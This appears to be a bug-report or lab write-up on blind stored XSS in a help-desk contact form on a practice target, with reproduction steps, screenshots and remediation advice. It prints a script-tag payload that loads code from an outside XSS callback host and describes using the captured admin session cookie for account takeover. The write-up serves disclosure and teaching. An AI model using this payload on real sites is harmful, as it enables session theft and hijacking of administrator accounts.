## Blind XSS - DeskFlow Help Center

## Title
BLIND STORED XSS IN CONTACT SUPPORT FORM

## Description
**Affected URL:** `https://deskflow.pwnedbox.site/`

A blind stored Cross-Site Scripting (XSS) vulnerability exists in the "Contact Support" feature of the application. User input submitted through the contact support fields is stored server-side without sanitization and rendered back unencoded when an administrator views the submitted ticket in the admin panel. Because the attacker cannot directly observe the execution (it only fires in a privileged user's browser), an out-of-band XSS callback service was used to confirm execution, and the captured session cookie demonstrates full account takeover.

This is a security issue because the injected script is persisted in the support ticket data and executes in the administrator's browser context, with the administrator's session privileges, when the ticket is viewed, without the attacker needing visibility into the admin panel.

## Steps to Reproduce
1. Open `https://deskflow.pwnedbox.site/` and navigate to the "Contact Support" option.
2. Enter the payload `'"><script src=https://xss.report/c/navi></script>` into all available fields of the contact support form and submit.
3. Log in to the lab's admin interface.
4. Open the submitted ticket and inspect the page source code.
5. Observe that the stored payload executes in the administrator's browser, loading the external script from the XSS callback domain.
6. Check the XSS callback dashboard (xss.report) and confirm that a callback was captured, including the administrator's session cookie.
7. Use the captured session cookie to authenticate as the administrator, confirming full account takeover.

## POC

Step 1: Submit the contact support form with payload `'"><script src=https://xss.report/c/navi></script>` in all available fields.

<img width="719" height="530" alt="image" src="https://github.com/user-attachments/assets/335ae7c4-d908-4d7e-ac76-635ca3526b2a" />

<img width="707" height="509" alt="image" src="https://github.com/user-attachments/assets/60cbf882-7712-4f13-9798-67dc554ac57f" />

Step 2: Log in to the admin panel, open the submitted ticket, and inspect the source code.

<img width="718" height="464" alt="image" src="https://github.com/user-attachments/assets/951069f3-2174-400d-a5b3-4491b0b84729" />

<img width="719" height="335" alt="image" src="https://github.com/user-attachments/assets/0d758af4-4464-48f4-a0e8-6c0001d1daca" />

Step 3: Check the XSS callback dashboard for the captured request and session cookie.

<img width="719" height="503" alt="image" src="https://github.com/user-attachments/assets/95d489fd-1e62-4d3a-bad2-42a25cd74c56" />

Use the captured cookie to access the admin account.

**Result:** The unsanitized payload is stored server-side and executes when viewed by the administrator, loading the external script, capturing the admin's session cookie, and allowing full admin account takeover using that cookie, confirming blind stored XSS.

## Impact
1. Attacker-controlled script executes in the administrator's browser session.
2. Admin session cookie is captured, enabling full account takeover.
3. Attacker gains complete control of the administrator's account and privileges.
4. Attacker gains visibility into privileged admin panel content/actions via the callback.
5. The attacker can pivot to further attacks using the compromised admin session.

## Remediation
1. Apply output encoding to all contact support fields wherever they are rendered, especially in the admin panel.
2. Sanitize and validate input server-side before storing it, rejecting HTML/script content.
3. Set `HttpOnly`, `Secure`, and `SameSite` flags on session cookies to prevent cookie theft via XSS.
4. Enforce a strict CSP to block loading of external scripts and inline script execution.
5. Treat all user-submitted content as untrusted, including in internal/admin-only views.
